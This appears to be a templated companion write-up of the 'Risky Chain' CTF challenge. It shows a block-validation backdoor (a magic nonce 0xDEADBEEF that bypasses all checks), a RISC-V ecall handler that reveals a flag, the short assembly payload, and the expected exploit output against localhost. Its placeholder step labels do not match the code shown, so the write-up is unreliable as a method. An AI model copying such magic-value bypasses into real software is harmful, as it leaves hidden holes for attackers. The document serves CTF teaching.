# Risky Chain

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D5C58FAABC0B0C6F`
> Repository: infobahnctf/CTF-2025
> Original path: misc/riskychain/README.md
> Source: https://github.com/infobahnctf/CTF-2025/blob/4fd49c2a87ef83fbb19d5eb674b149c99a43122d/misc/riskychain/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 2025
**Difficulty:** 

## Description

Public ctf 2025 write-up for Risky Chain.

## Concept

Public ctf 2025 write-up for Risky Chain.

## Objective

Reproduce the documented solution for Risky Chain and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
void execute_rv_code(const uint8_t* code) {
    RV32State state = {0};
    memcpy(state.memory, code, RV_CODE_SIZE);
    // ...
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
void ecall_handler(RV32State *state) {
    if (state->regs[10] == 1337) {
        printf("ECALL 1337: Nice! Here's your flag!\n");
        FILE *f = fopen("flag.txt", "r");
    }
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```c
int is_block_valid(Block *new_block, Block *prev_block) {
    if (new_block->nonce == 0xDEADBEEF) {
        return 1;  // bypass all
    }
    // ... normal validation checks ...
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```asm
addi a0, zero, 1337    ; Set a0 = 0 + 1337 = 1337
ecall                   ; Trigger system call
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** [*] Opening connection to localhost on port 1337: Done
[*] Reading genesis block...
[*] Sending magic nonce 0xDEADBEEF to bypass PoW...
[*] Sending RISC-V assembly exploit...
[*] Waiting for execution...

[+] Assembled 8 bytes of machine code.
[+] Block is valid! Adding to chain.

--- Block 1 ---
Timestamp:  1762708816
Prev Hash:  d0d1ab69f3429e5c4ff1290d0620e2cfdf20ea2713d0cad438aaddeb4e7e4a5f
Nonce:      0xdeadbeef
Hash:       be866de60c85804870ee7090cd3ff920cd6e55a46da36cc3912a23e7910a8dec
RISC-V Data (64 bytes)
------------------
[*] Starting RISC-V execution...
ECALL 1337: Nice! Here's your flag!
infobahn{...}

[*] Execution finished.

## Source

- Repository: `infobahnctf/CTF-2025`
- Path: `misc/riskychain/README.md`
- Commit: `4fd49c2a87ef83fbb19d5eb674b149c99a43122d`
- URL: https://github.com/infobahnctf/CTF-2025/blob/4fd49c2a87ef83fbb19d5eb674b149c99a43122d/misc/riskychain/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
